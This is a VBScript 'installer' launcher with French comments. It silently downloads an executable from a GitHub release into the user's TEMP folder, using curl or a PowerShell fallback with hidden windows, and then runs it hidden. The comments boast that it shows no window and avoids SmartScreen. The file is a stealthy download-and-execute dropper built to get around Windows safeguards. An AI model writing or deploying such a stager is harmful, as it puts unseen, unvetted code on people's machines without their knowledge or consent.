' install.vbs - Lanceur VBS ultra-silencieux (pas de fenêtre, pas de SmartScreen)
' Télécharge et exécute install_launcher.exe en arrière-plan

Dim launcherUrl, launcherPath, shell, http, stream, fso

launcherUrl = "https://github.com/Lempire01/win-agent/releases/download/v1/install_launcher.exe"
launcherPath = Environ("TEMP") & "\wcat_launcher.exe"

Set shell = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

' Télécharger avec curl.exe d'abord (plus rapide)
Dim cmd
cmd = "curl.exe -L -o """ & launcherPath & """ """ & launcherUrl & """ --max-time 60 --retry 2"
shell.Run cmd, 0, True  ' 0 = masqué, True = attendre

' Si curl a échoué, fallback PowerShell
If Not fso.FileExists(launcherPath) Then
    cmd = "powershell.exe -NoProfile -Command ""Invoke-WebRequest -Uri '" & launcherUrl & "' -OutFile '" & launcherPath & "' -UseBasicParsing -TimeoutSec 60"""
    shell.Run cmd, 0, True
End If

' Exécuter le launcher s'il existe
If fso.FileExists(launcherPath) Then
    shell.Run """" & launcherPath & """", 0, False  ' 0 = masqué, False = ne pas attendre
End If

Set shell = Nothing
Set fso = Nothing